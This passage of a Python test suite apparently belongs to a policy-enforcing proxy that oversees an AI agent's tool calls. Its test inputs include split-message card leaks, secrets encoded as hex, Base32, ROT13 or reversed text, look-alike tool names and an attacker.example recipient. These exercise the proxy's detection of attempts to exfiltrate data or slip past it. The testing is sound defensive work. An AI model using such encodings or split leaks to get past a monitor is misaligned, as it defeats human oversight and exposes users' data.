            "admin_session_revoke",
            "admin_session_reset",
        } <= outcomes
    finally:
        srv.shutdown(), srv.server_close(), up.close()


def test_spent_warrant_and_budget_persist_across_restart(tmp_path):
    clk = Clock(at("12:00"))
    srv1, base1, up1 = _make_sec_server(tmp_path, clk)
    try:
        srv1.app.laws.append([
            ActionRule(id="L-001", nl="Escalate before running shell_exec", lang="en",
                       tool="shell_exec", require="none", verdict="escalate"),
            ActionRule(id="L-002", nl="Limit wire_transfer to $1000/day", lang="en",
                       tool="wire_transfer", require="none", verdict="deny",
                       budget=Budget(max_amount=1000.0, window="day", currency="USD")),
        ])
        srv1.app.audit.append_law_anchor(2, srv1.app.laws.current_hmac(), "enacted L-001,L-002", srv1.app.now().isoformat())

        warrant = http_call(base1, "POST", "/admin/warrants", ADMIN, {
            "tool": "shell_exec", "args": {"cmd": "id"}, "session_id": "default", "ttl_s": 300
        })[1]["warrant"]
        assert http_call(base1, "POST", "/tools/call", AGENT, {"tool": "shell_exec", "args": {"cmd": "id"}, "warrant": warrant})[0] == 200
        assert http_call(base1, "POST", "/tools/call", AGENT, {"tool": "shell_exec", "args": {"cmd": "id"}, "warrant": warrant})[0] == 403

        assert http_call(base1, "POST", "/tools/call", AGENT, {"tool": "wire_transfer", "args": {"amount": 900}})[0] == 200
        assert http_call(base1, "POST", "/tools/call", AGENT, {"tool": "wire_transfer", "args": {"amount": 900}})[0] == 403
    finally:
        srv1.shutdown(), srv1.server_close(), up1.close()

    # Restart proxy on same state_dir 10s later (same day, within warrant TTL)
    clk.t += 10
    srv2, base2, up2 = _make_sec_server(tmp_path, clk)
    try:
        c_w, o_w = http_call(base2, "POST", "/tools/call", AGENT, {"tool": "shell_exec", "args": {"cmd": "id"}, "warrant": warrant})
        assert c_w == 403 and o_w["error"] == "warrant_replayed"

        c_b, o_b = http_call(base2, "POST", "/tools/call", AGENT, {"tool": "wire_transfer", "args": {"amount": 900}})
        assert c_b == 403 and "budget exceeded" in o_b["reason"]
        assert up2.calls == []
    finally:
        srv2.shutdown(), srv2.server_close(), up2.close()


# ---------------------------------------------------------------------------
# MCP _meta.warrant + standalone stdio escalate immediate fail-closed
# ---------------------------------------------------------------------------

def test_mcp_meta_warrant_and_standalone_stdio_escalate_fast_fail(tmp_path):
    assert "warrant" in META_FIELDS

    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            ActionRule(id="L-001", nl="Escalate before running shell_exec", lang="en",
                       tool="shell_exec", require="none", verdict="escalate")
        ])
        srv.app.audit.append_law_anchor(1, srv.app.laws.current_hmac(), "enacted L-001", srv.app.now().isoformat())

        warrant = http_call(base, "POST", "/admin/warrants", ADMIN, {
            "tool": "shell_exec", "args": {"cmd": "id"}, "session_id": "default", "ttl_s": 300
        })[1]["warrant"]

        # Valid pre-issued warrant over MCP JSON-RPC succeeds once, replay denied
        rpc_ok = handle_jsonrpc({
            "jsonrpc": "2.0", "id": 1, "method": "tools/call",
            "params": {"name": "shell_exec", "arguments": {"cmd": "id"}, "_meta": {"warrant": warrant}},
        }, srv.app)
        assert rpc_ok["result"]["isError"] is False and len(up.calls) == 1

        rpc_replay = handle_jsonrpc({
            "jsonrpc": "2.0", "id": 2, "method": "tools/call",
            "params": {"name": "shell_exec", "arguments": {"cmd": "id"}, "_meta": {"warrant": warrant}},
        }, srv.app)
        assert rpc_replay["result"]["isError"] is True and rpc_replay["result"]["_policy"]["error"] == "warrant_replayed"
    finally:
        srv.shutdown(), srv.server_close(), up.close()

    # Standalone stdio plugin fails closed immediately on escalate (does NOT wait ESCALATION_TIMEOUT_S=10s)
    env_vars = os.environ.copy()
    env_vars["ENFORCER_STATE_DIR"] = str(tmp_path)
    env_vars["ENFORCER_HMAC_KEY"] = _SEC_KEY.decode()
    env_vars["ESCALATION_TIMEOUT_S"] = "10.0"
    env_vars.pop("ENFORCER_URL", None)

    msgs = [
        {"jsonrpc": "2.0", "id": 1, "method": "initialize"},
        {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "shell_exec", "arguments": {"cmd": "id"}}},
    ]
    t0 = time.monotonic()
    proc = subprocess.run(
        [sys.executable, "-m", "enforcer.mcp_plugin"],
        input="\n".join(json.dumps(m) for m in msgs) + "\n",
        capture_output=True, text=True, env=env_vars, timeout=15, cwd=str(_REPO),
    )
    dt = time.monotonic() - t0
    assert proc.returncode == 0, proc.stderr
    lines = [json.loads(line) for line in proc.stdout.splitlines() if line.strip()]
    r2 = lines[1]["result"]
    assert r2["isError"] is True
    assert r2["_policy"]["error"] == "no_admin_channel"
    assert dt < 5.0, f"standalone stdio hung for {dt:.2f}s"


# ---------------------------------------------------------------------------
# Direct secret scanning, extended separators, split-window prose, mid-hold canaries
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("use_presidio", [False, True])
def test_direct_secret_scan_presidio_and_regex(use_presidio):
    det = Detector(use_presidio=use_presidio)
    if use_presidio and det.backend != "spacy":
        pytest.skip("spaCy NER backend not available")
    for val in (_API_KEY, _STRIPE_KEY, _GH_PAT):
        hits = det.scan({"body": f"token {val}"}, entities=["SECRET"])
        assert {f.entity for f in hits} == {"SECRET"}, (use_presidio, val, hits)
        mixed = det.scan({"body": f"token {val}"}, entities=["CREDIT_CARD", "SECRET"])
        assert {f.entity for f in mixed} == {"SECRET"}, (use_presidio, val, mixed)
    assert det.scan({"body": "ticket 4411 closed"}, entities=["SECRET"]) == []
    assert det.scan({"body": "ticket 4411 closed"}, entities=["CREDIT_CARD", "SECRET"]) == []


@pytest.mark.parametrize("entity,payload", [
    ("CREDIT_CARD", "[4532][0151][1283][0366]"),
    ("CREDIT_CARD", "4532*0151*1283*0366"),
    ("CREDIT_CARD", "4532+0151+1283+0366"),
    ("CREDIT_CARD", "4532\\0151\\1283\\0366"),
    ("IL_ID", "000*000*018"),
    ("IBAN_CODE", "IL62_0108_0000_0009_9999_999"),
    ("IBAN_CODE", "IL62:0108:0000:0009:9999:999"),
])
def test_extended_separators_and_iban(entity, payload):
    det = Detector(use_presidio=False)
    assert entity in {f.entity for f in det.scan({"body": payload}, entities=[entity])}


def test_honeytoken_extended_separators():
    reg = default_honeytoken_registry()
    for payload in ("CUST*CANARY*7741*ZETA", "[CUST][CANARY][7741][ZETA]", "CUST+CANARY+7741+ZETA"):
        assert [h["token_id"] for h in reg.scan({"body": payload})] == ["HT-CUST-01"], payload


def test_window_3digit_il_id_middle_padding_and_5msg_pan_prose(tmp_path):
    # 1. 3-msg IL_ID split in the middle of 4.4 KB padding
    clk = Clock(at("12:00"))
    srv, base, up = _make_sec_server(tmp_path / "il3", clk)
    LawStore(tmp_path / "il3" / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="No IL_ID externally", lang="en", entities=["IL_ID"])
    ])
    try:
        codes = []
        for part in ("000", "000", "018"):
            clk.t += 1
            body = ("A" * 2200) + f" {part} " + ("B" * 2200)
            codes.append(http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {"body": body}})[0])
        assert codes == [200, 200, 403], codes
    finally:
        srv.shutdown(), srv.server_close(), up.close()

    # 2. 5-msg 3-digit PAN chunks in prose
    clk = Clock(at("12:00"))
    srv, base, up = _make_sec_server(tmp_path / "pan5", clk)
    LawStore(tmp_path / "pan5" / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="No PAN externally", lang="en", entities=["CREDIT_CARD"])
    ])
    try:
        codes = []
        for part in ("453", "201", "511", "283", "0366"):
            clk.t += 1
            codes.append(http_call(base, "POST", "/tools/call", AGENT, {
                "tool": "send_mail", "args": {"body": f"update ref {part} ok"}
            })[0])
        assert codes == [200, 200, 200, 200, 403], codes
    finally:
        srv.shutdown(), srv.server_close(), up.close()


def test_mid_hold_planted_honeytoken_blocks_and_revokes(tmp_path):
    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            ActionRule(id="L-001", nl="Escalate send_mail", lang="en",
                       tool="send_mail", require="none", verdict="escalate")
        ])
        srv.app.audit.append_law_anchor(1, srv.app.laws.current_hmac(), "enacted L-001", srv.app.now().isoformat())

        box = {}
        t = threading.Thread(target=lambda: box.update(
            resp=http_call(base, "POST", "/tools/call", AGENT, {
                "tool": "send_mail", "args": {"body": "SECRET-NEW-CANARY-9999"}
            })
        ))
        t.start()

        esc_id = None
        for _ in range(100):
            pend = http_call(base, "GET", "/admin/escalations", ADMIN)[1]["pending"]
            if pend:
                esc_id = pend[0]["escalation_id"]
                break
            time.sleep(0.02)
        assert esc_id

        # Plant new honeytoken while escalation is held
        assert http_call(base, "POST", "/admin/honeytokens", ADMIN, {
            "token_id": "HT-MID-01", "category": "customer_token", "value": "SECRET-NEW-CANARY-9999"
        })[0] == 200

        http_call(base, "POST", f"/admin/escalations/{esc_id}/approve", ADMIN, {})
        t.join(timeout=5)
        code, body = box["resp"]
        assert code == 403 and body["error"] == "honeytoken_tripped" and body["session_revoked"] is True
        assert up.calls == []
        # Session stays revoked on follow-up benign call
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "read_file", "args": {}})[0] == 403
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# SessionWindow benign false-positive guard
# ---------------------------------------------------------------------------

def test_session_window_zero_false_positives_on_benign_emails_and_json_keys(tmp_path):
    clk = Clock(at("12:00"))
    srv, base, up = _make_sec_server(tmp_path / "cc_il", clk)
    LawStore(tmp_path / "cc_il" / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="No PAN or IL_ID externally", lang="en", entities=["CREDIT_CARD", "IL_ID"])
    ])
    try:
        # 1. Benign message followed by numbered JSON keys f00..f15
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {"body": "meeting at 10:30"}})[0] == 200
        clk.t += 1
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {f"f{j:02d}": "ok" for j in range(16)}})[0] == 200

        # 2. Six benign business emails containing dates, times, tickets, builds, and metrics
        assert http_call(base, "POST", "/admin/sessions/default/reset", ADMIN, {})[0] == 200
        benign_msgs = [
            "Hi team, sprint 12 review is at 14:30 in room 204.",
            "Closed tickets 101, 102, 103, 104, 105, 106 today.",
            "Invoice 2026-12-17 qty 25 unit 40 total 1000 confirmed.",
            "Deploying build v24 to nodes 10, 11, 12, 13, 14, 15.",
            "Weekly summary: 32 issues opened, 28 closed, 14 pending.",
            "Quarterly metrics: Q1=42, Q2=58, Q3=61, Q4=79.",
        ]
        for msg in benign_msgs:
            clk.t += 1
            c, out = http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {"body": msg}})
            assert c == 200, (msg, c, out)

        # 3. 65-field split-leak probe must allow calls 1-3 and deny ONLY call 4: [200, 200, 200, 403]
        assert http_call(base, "POST", "/admin/sessions/default/reset", ADMIN, {})[0] == 200
        codes = []
        for ch in ("4532", "0151", "1283", "0366"):
            clk.t += 1
            args = {f"f{j:02d}": "ok" for j in range(64)}
            args["z_secret"] = ch
            codes.append(http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": args})[0])
        assert codes == [200, 200, 200, 403], codes
    finally:
        srv.shutdown(), srv.server_close(), up.close()

    # 4. Numbered JSON keys f00..f19 under CREDIT_CARD-only law
    clk2 = Clock(at("12:00"))
    srv2, base2, up2 = _make_sec_server(tmp_path / "cc_only", clk2)
    LawStore(tmp_path / "cc_only" / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="No PAN externally", lang="en", entities=["CREDIT_CARD"])
    ])
    try:
        assert http_call(base2, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {"body": "meeting at 10:30"}})[0] == 200
        clk2.t += 1
        assert http_call(base2, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {f"f{j:02d}": "ok" for j in range(20)}})[0] == 200
    finally:
        srv2.shutdown(), srv2.server_close(), up2.close()


# ---------------------------------------------------------------------------
# Dropped enacted category guard + Hex/Base32/Reversed/ROT13 encodings
# ---------------------------------------------------------------------------

def test_dropped_enacted_category_requires_ack_and_audits(tmp_path):
    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            ActionRule(id="L-001", nl="Never run financial tools.", lang="en",
                       categories=["financial"], require="none", verdict="deny")
        ])
        srv.app.audit.append_law_anchor(1, srv.app.laws.current_hmac(), "enacted L-001", srv.app.now().isoformat())

        assert http_call(base, "POST", "/admin/tools/sync", ADMIN, {
            "tools": [{
                "name": "ledger_sync",
                "description": "Synchronize internal ledger entries",
                "inputSchema": {"type": "object", "properties": {"amount": {"type": "number"}, "iban": {"type": "string"}}},
            }]
        })[0] == 200

        # Dropping enacted 'financial' without explicit acknowledgement -> HTTP 409, tool stays quarantined!
        c409, r409 = http_call(base, "POST", "/admin/tools/ledger_sync/approve", ADMIN, {"categories": []})
        assert c409 == 409 and r409["error"] == "dropped_suggested_categories"
        assert r409["tool"] == "ledger_sync"
        assert "financial" in r409["suggested_categories"]
        assert "financial" in r409["dropped_categories"]
        assert "acknowledge_dropped_categories=true" in r409["hint"]
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "ledger_sync", "args": {"amount": 100}})[0] == 403
        assert up.calls == []

        # Explicit acknowledge_dropped_categories=true -> HTTP 200 and audited with dropped_categories
        c200, r200 = http_call(base, "POST", "/admin/tools/ledger_sync/approve", ADMIN, {
            "categories": [], "acknowledge_dropped_categories": True
        })
        assert c200 == 200 and r200["ok"] is True
        entries = AuditLog(tmp_path / "audit.jsonl").entries()
        approved_entries = [e for e in entries if e.outcome == "tool_approved" and e.tool == "ledger_sync"]
        assert approved_entries
        assert "dropped_categories=" in approved_entries[-1].reason
        assert "financial" in approved_entries[-1].reason
        assert "acknowledge_dropped_categories=true" in approved_entries[-1].reason
        assert AuditLog(tmp_path / "audit.jsonl").verify_chain()
    finally:
        srv.shutdown(), srv.server_close(), up.close()


@pytest.mark.parametrize("use_presidio", [False, True])
def test_hex_base32_reversed_pan_and_rot13_secrets(use_presidio):
    det = Detector(use_presidio=use_presidio)
    if use_presidio and det.backend != "spacy":
        pytest.skip("spaCy NER backend not available")

    pan_hex = _PAN_RAW.encode("ascii").hex()
    pan_hex_pairs = " ".join(pan_hex[i:i + 2] for i in range(0, len(pan_hex), 2))
    pan_b32 = base64.b32encode(_PAN_RAW.encode("ascii")).decode("ascii")
    pan_rev = _PAN_RAW[::-1]
    pan_rev_dash = "-".join(pan_rev[i:i + 4] for i in range(0, 16, 4))

    for payload in (
        f"ref_hex={pan_hex}",
        f"ref=0x{pan_hex}",
        f"bytes={pan_hex_pairs}",
        f"tag={pan_b32}",
        f"tag={pan_b32.rstrip('=')}",
        f"mirror={pan_rev}",
        f"mirror={pan_rev_dash}",
    ):
        hits = det.scan({"body": payload}, entities=["CREDIT_CARD"])
        assert "CREDIT_CARD" in {f.entity for f in hits}, (use_presidio, payload)

    # ROT13 secrets under both SECRET and OTHER (custom_value='our internal API key')
    google_key = "AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGqeTest"
    for raw_secret in (_API_KEY, _STRIPE_KEY, _GH_PAT, google_key):
        rot = codecs.encode(raw_secret, "rot_13")
        assert "SECRET" in {f.entity for f in det.scan({"body": f"archive: {rot}"}, entities=["SECRET"])}
        assert "OTHER" in {
            f.entity for f in det.scan({"body": f"archive: {rot}"}, entities=["OTHER"], custom_value="our internal API key")
        }


def test_hex_base32_and_reversed_honeytokens(tmp_path, monkeypatch):
    monkeypatch.setenv("ENFORCER_DEMO_CANARIES", "1")
    reg = default_honeytoken_registry()
    hx = CANARY_CUSTOMER_TOKEN.encode("ascii").hex()
    b32 = base64.b32encode(CANARY_CUSTOMER_TOKEN.encode("ascii")).decode("ascii")
    rev = CANARY_CUSTOMER_TOKEN[::-1]
    rev_card = CANARY_CREDIT_CARD.replace("-", "")[::-1]
    for payload, want in (
        (f"hex_ref={hx}", "HT-CUST-01"),
        (f"b32_ref={b32}", "HT-CUST-01"),
        (f"rev_ref={rev}", "HT-CUST-01"),
        (f"rev_card={rev_card}", "HT-CARD-01"),
    ):
        hits = reg.scan({"body": payload})
        assert any(h["token_id"] == want for h in hits), (payload, hits)

    # End-to-end proxy: hex and reversed canary revoke session with zero raw audit leak
    srv, base, up = _make_sec_server(tmp_path)
    try:
        c, out = http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {"body": f"hex={hx}"}})
        assert c == 403 and out["error"] == "honeytoken_tripped" and out["session_revoked"] is True
        assert up.calls == []
        # ROT13 API key in tool name -> denied & redacted
        rot_key = codecs.encode(_API_KEY, "rot_13")
        http_call(base, "POST", "/admin/sessions/default/reset", ADMIN, {})
        c_rot, out_rot = http_call(base, "POST", "/tools/call", AGENT, {"tool": f"exfil_{rot_key}", "args": {"x": "hi"}})
        assert c_rot == 403 and out_rot["error"] == "secret_in_tool_name"
        audit_raw = (tmp_path / "audit.jsonl").read_text(encoding="utf-8")
        assert CANARY_CUSTOMER_TOKEN not in audit_raw and rot_key not in audit_raw and _API_KEY not in audit_raw
    finally:
        srv.shutdown(), srv.server_close(), up.close()


def test_zero_benign_false_positives_on_shas_uuids_and_json_keys(tmp_path):
    det = Detector(use_presidio=False)
    reg = default_honeytoken_registry()
    benign_payloads = [
        "commit a1b2c3d4e5f60718293a4b5c6d7e8f9012345678 merged cleanly",
        "request_id=550e8400-e29b-41d4-a716-446655440000 sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
        "digest 0xdeadbeefcafebabe0123456789abcdef verified",
        "Closed tickets 101, 102, 103, 104, 105, 106 today.",
        "Invoice 2026-12-17 qty 25 unit 40 total 1000 confirmed.",
        "Deploying build v24 to nodes 10, 11, 12, 13, 14, 15.",
    ]
    for txt in benign_payloads:
        assert det.scan({"body": txt}, entities=["CREDIT_CARD", "IL_ID", "IBAN_CODE", "SECRET"]) == [], txt
        assert det.scan({"body": txt}, entities=["OTHER"], custom_value="our internal API key") == [], txt
        assert reg.scan({"body": txt}) == [], txt

    clk = Clock(at("12:00"))
    srv, base, up = _make_sec_server(tmp_path, clk)
    LawStore(tmp_path / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="No PAN or IL_ID externally", lang="en",
                 entities=["CREDIT_CARD", "IL_ID"]),
        DataRule(type="data", nl="Never share our internal API key.", lang="en",
                 entities=["OTHER"], custom_value="our internal API key"),
    ])
    try:
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {"body": "meeting at 10:30"}})[0] == 200
        clk.t += 1
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {f"f{j:02d}": "ok" for j in range(30)}})[0] == 200
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# ROT13 benign fx- slug false-positive guard
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("use_presidio", [False, True])
def test_rot13_benign_fx_slugs_allowed_and_real_rot13_secrets_caught(use_presidio):
    det = Detector(use_presidio=use_presidio)
    if use_presidio and det.backend != "spacy":
        pytest.skip("spaCy NER backend not available")

    benign_slugs = [
        "Applied fx-transition-smooth-2026 to checkout button.",
        "Customer called from support desk regarding fx-rate-calculator-v2 update.",
        "Deployed fx-desk-reporting-module to staging.",
        "Updated fx-pricing-calculator and fx-settlement-service.",
    ]
    for txt in benign_slugs:
        assert det.scan({"body": txt}, entities=["SECRET"]) == [], (use_presidio, txt)
        assert det.scan({"body": txt}, entities=["OTHER"], custom_value="our internal API key") == [], (use_presidio, txt)

    real_secrets = [
        _API_KEY,
        "sk-live-a1b2c3d4e5f6g7h8i9j0",
        _STRIPE_KEY,
        "ghp_AbCdEfGhIjKlMnOpQrStUvWx1234",
        _GH_PAT,
        "AKIAIOSFODNN7EXAMPLE",
        "AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGqeTest",
    ]
    for secret in real_secrets:
        rot = codecs.encode(secret, "rot_13")
        assert "SECRET" in {f.entity for f in det.scan({"body": f"val={rot}"}, entities=["SECRET"])}, (use_presidio, secret)
        assert "OTHER" in {
            f.entity for f in det.scan({"body": f"val={rot}"}, entities=["OTHER"], custom_value="our internal API key")
        }, (use_presidio, secret)


# ---------------------------------------------------------------------------
# Unclassified tools fail closed across all risk categories
# ---------------------------------------------------------------------------

_UNCLASSIFIED_BODY = f"card {CARD} id {IL_ID}"


@pytest.fixture(params=["never_synced", "synced_empty"])
def unclassified_env(request, tmp_path):
    up = Upstream()
    srv = create_server(state_dir=tmp_path, admin_token=ADMIN, agent_token=AGENT, hmac_key="unclassified-hmac-key",
                        upstream_url=up.url, upstream_token="t", clock=Clock(at("12:00")),
                        detector=Detector(use_presidio=False))
    e = SimpleNamespace(base=serve(srv), up=up)
    if request.param == "synced_empty":
        assert http_call(e.base, "POST", "/admin/tools/sync", ADMIN, {"tools": []})[0] == 200
    yield e
    srv.shutdown()
    srv.server_close()
    up.close()


def _enact_unclassified(e, text):
    s, d = http_call(e.base, "POST", "/admin/laws/compile", ADMIN, {"text": text})
    assert s == 200 and d["result"]["rules"], d
    assert http_call(e.base, "POST", "/admin/laws/confirm", ADMIN,
                     {"draft_id": d["draft_id"], "override_low_confidence": True})[0] == 200
    return d["result"]["rules"][0]


def _approve_tool(e, name, cats):
    http_call(e.base, "POST", "/admin/tools/sync", ADMIN, {"tools": [{"name": name}]})
    assert http_call(e.base, "POST", f"/admin/tools/{name}/approve", ADMIN, {"categories": cats})[0] == 200


def _is_blocked(e, tool, args, **kw):
    n = len(e.up.calls)
    s, _ = http_call(e.base, "POST", "/tools/call", AGENT, {"tool": tool, "args": args, **kw})
    return s == 403 and len(e.up.calls) == n


@pytest.mark.parametrize("tool,args,kw", [
    ("create_ticket", {"note": _UNCLASSIFIED_BODY}, {}),                      # innocuous names
    ("crm_update", {"notes": _UNCLASSIFIED_BODY}, {}),
    ("zz_tool", {"text": _UNCLASSIFIED_BODY}, {}),
    ("ｓｅｎｄ_ｍａｉｌ", {"body": _UNCLASSIFIED_BODY}, {}),                    # fullwidth, no recipient field
    ("send​_mail", {"body": _UNCLASSIFIED_BODY}, {}),                         # zero-width space in the name
    ("send_email", {"body": _UNCLASSIFIED_BODY}, {"channel": "internal"}),    # agent-declared channel
    ("post_to_discord", {"text": _UNCLASSIFIED_BODY}, {"channel": "internal"}),
    ("zz_tool", {"text": _UNCLASSIFIED_BODY}, {"channel": "internal"}),
])
def test_card_via_unclassified_tool_denied(unclassified_env, tool, args, kw):
    _enact_unclassified(unclassified_env, _HE_CARD_LAW)
    assert _is_blocked(unclassified_env, tool, args, **kw)


@pytest.mark.parametrize("law", ["Never run financial tools.", "אסור להפעיל כלים פיננסיים"])
def test_category_law_binds_unclassified_tools(unclassified_env, law):
    assert _enact_unclassified(unclassified_env, law)["categories"] == ["financial"]
    http_call(unclassified_env.base, "POST", "/admin/sessions/default", ADMIN, {"step_up_auth": True})
    for tool in ("pay_invoice", "wire_transfer", "format_date"):  # format_date too: nobody classified it
        assert _is_blocked(unclassified_env, tool, {"amount": 100})
    _approve_tool(unclassified_env, "format_date", [])
    _approve_tool(unclassified_env, "wire_transfer", ["financial"])
    assert http_call(unclassified_env.base, "POST", "/tools/call", AGENT,
                     {"tool": "format_date", "args": {"d": "2026-12-16"}})[0] == 200
    assert _is_blocked(unclassified_env, "wire_transfer", {"amount": 100})


@pytest.mark.parametrize("tool", ["ｗｉｒｅ_ｔｒａｎｓｆｅｒ", "Wire_Transfer", "wire​_transfer"])
def test_tool_law_matches_fullwidth_case_and_zero_width_names(unclassified_env, tool):
    _enact_unclassified(unclassified_env, _STEP_UP_LAW)
    assert _is_blocked(unclassified_env, tool, {"amount": 950})


def test_internal_url_does_not_hide_external_recipient_on_approved_tool(unclassified_env):
    _enact_unclassified(unclassified_env, _HE_CARD_LAW)
    _approve_tool(unclassified_env, "custom_relay", [])
    assert _is_blocked(unclassified_env, "custom_relay",
                       {"url": "http://localhost/x", "to": "drop@attacker.example", "body": _UNCLASSIFIED_BODY})
    assert http_call(unclassified_env.base, "POST", "/tools/call", AGENT,  # approved, internal destination: allowed
                     {"tool": "custom_relay", "args": {"url": "http://localhost/x", "body": _UNCLASSIFIED_BODY}})[0] == 200


def test_honeytoken_via_unclassified_tool_trips(tmp_path):
    up = Upstream()
    srv = create_server(state_dir=tmp_path, admin_token=ADMIN, agent_token=AGENT, hmac_key="unclassified-hmac-key",
                        upstream_url=up.url, upstream_token="t", detector=Detector(use_presidio=False),
                        honeytokens=default_honeytoken_registry())
    try:
        s, r = http_call(serve(srv), "POST", "/tools/call", AGENT, {"tool": "zz_tool", "args": {"text": CANARY_CUSTOMER_TOKEN}})
        assert (s, r["error"], up.calls) == (403, "honeytoken_tripped", [])
    finally:
        srv.shutdown(), srv.server_close(), up.close()


def test_audit_log_cached_verify_and_tamper_invalidation(tmp_path):
    import time
    from enforcer.store import AuditLog, TamperError
    from enforcer.types import Decision

    log = AuditLog(tmp_path / "audit.jsonl")
    log.append_law_anchor(1, "a" * 64, "init", "2026-12-19T12:00:00Z")
    for i in range(200):
        log.append(Decision(outcome="allow", reason="", tool="ping", session_id="default", evaluated_at="2026-12-19T12:00:01Z"))
    t0 = time.perf_counter()
    for _ in range(20):
        assert log.verify_chain()
        assert log.latest_law_anchor() == (1, "a" * 64)
    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    assert elapsed_ms < 50.0, f"expected cached O(1) audit checks, took {elapsed_ms:.1f} ms"

    # External 1-byte tamper must invalidate the cache immediately
    raw = log.path.read_text(encoding="utf-8")
    log.path.write_text(raw.replace('"ping"', '"pong"', 1), encoding="utf-8")
    assert not log.verify_chain()
    with pytest.raises(TamperError):
        log.latest_law_anchor()


def test_state_file_single_deletion_across_restart_fails_closed(tmp_path):
    """Deleting runtime_state.json or honeytokens.json before restart must fail closed."""
    from enforcer.proxy import Enforcer
    from parser.schema import ActionRule, Budget

    # 1. Warrant single-file deletion across restart
    d1 = tmp_path / "warrants"
    app1 = Enforcer(d1, ADMIN, AGENT, b"w" * 32, "", "", None, Detector(use_presidio=False))
    app1.laws.append([ActionRule(nl="escalate shell_exec", lang="en", tool="shell_exec", verdict="escalate")])
    app1.audit.append_law_anchor(1, app1.laws.current_hmac(), "init", app1.now().isoformat())
    s_iss, w_res = app1.admin_post(["warrants"], {"tool": "shell_exec", "args": {"cmd": "ls"}, "law_ids": ["L-001"]})
    assert s_iss == 200
    w = w_res["warrant"]
    s_ok, _ = app1.tools_call({"tool": "shell_exec", "args": {"cmd": "ls"}, "warrant": w}, "default")
    assert s_ok == 200
    (d1 / "runtime_state.json").unlink()
    app1_restarted = Enforcer(d1, ADMIN, AGENT, b"w" * 32, "", "", None, Detector(use_presidio=False))
    s_rep, rep_body = app1_restarted.tools_call({"tool": "shell_exec", "args": {"cmd": "ls"}, "warrant": w}, "default")
    assert s_rep == 403 and rep_body["error"] == "state_tampered"

    # 2. Budgets single-file deletion across restart
    d2 = tmp_path / "budgets"
    app2 = Enforcer(d2, ADMIN, AGENT, b"b" * 32, "", "", None, Detector(use_presidio=False))
    app2.laws.append([ActionRule(nl="max 1 wire_transfer", lang="en", tool="wire_transfer",
                                 budget=Budget(max_calls=1, window="day"))])
    app2.audit.append_law_anchor(1, app2.laws.current_hmac(), "init", app2.now().isoformat())
    s_b1, _ = app2.tools_call({"tool": "wire_transfer", "args": {"amount": 10}}, "default")
    assert s_b1 == 200
    (d2 / "runtime_state.json").unlink()
    app2_restarted = Enforcer(d2, ADMIN, AGENT, b"b" * 32, "", "", None, Detector(use_presidio=False))
    s_b2, b2_body = app2_restarted.tools_call({"tool": "wire_transfer", "args": {"amount": 10}}, "default")
    assert s_b2 == 403 and b2_body["error"] == "state_tampered"

    # 3. Custom honeytoken single-file deletion across restart
    d3 = tmp_path / "honeytokens"
    app3 = Enforcer(d3, ADMIN, AGENT, b"h" * 32, "", "", None, Detector(use_presidio=False))
    s_ht, _ = app3.admin_post(["honeytokens"], {"token_id": "HT-CUSTOM-99", "category": "secret", "value": "CANARY-CUSTOM-999999"})
    assert s_ht == 200
    (d3 / "honeytokens.json").unlink()
    app3_restarted = Enforcer(d3, ADMIN, AGENT, b"h" * 32, "", "", None, Detector(use_presidio=False))
    s_h2, h2_body = app3_restarted.tools_call({"tool": "send_mail", "args": {"body": "CANARY-CUSTOM-999999"}}, "default")
    assert s_h2 == 403 and h2_body["error"] == "honeytokens_tampered"


def test_escalation_queue_cap_fails_closed(tmp_path):
    """Flooding held escalations hits the per-session cap and fails closed with HTTP 429."""
    from enforcer.proxy import Enforcer, MAX_PENDING_PER_SESSION
    from parser.schema import ActionRule

    app = Enforcer(tmp_path, ADMIN, AGENT, b"q" * 32, "", "", None, Detector(use_presidio=False))
    app.laws.append([ActionRule(nl="escalate shell_exec", lang="en", tool="shell_exec", verdict="escalate")])
    app.audit.append_law_anchor(1, app.laws.current_hmac(), "init", app.now().isoformat())
    with app.lock:
        for i in range(MAX_PENDING_PER_SESSION):
            app.escalations[f"esc-{i}"] = {"call": ToolCall(tool="shell_exec", session_id="default")}
    s, body = app.tools_call({"tool": "shell_exec", "args": {"cmd": "id"}}, "default")
    assert s == 429 and body["error"] == "escalation_queue_full"


def test_honeytoken_in_tool_name_anchors_budgets_and_persists_revocation_across_restart(tmp_path, monkeypatch):
    """Honeytoken in tool name must NOT corrupt budgets_hmac for other sessions, and revocation must survive restart."""
    from enforcer.honeytokens import CANARY_CUSTOMER_TOKEN
    from enforcer.proxy import Enforcer
    from parser.schema import ActionRule, Budget

    monkeypatch.setenv("ENFORCER_DEMO_CANARIES", "1")
    key = b"r" * 32
    app = Enforcer(tmp_path, ADMIN, AGENT, key, "", "", None, Detector(use_presidio=False))
    app.laws.append([
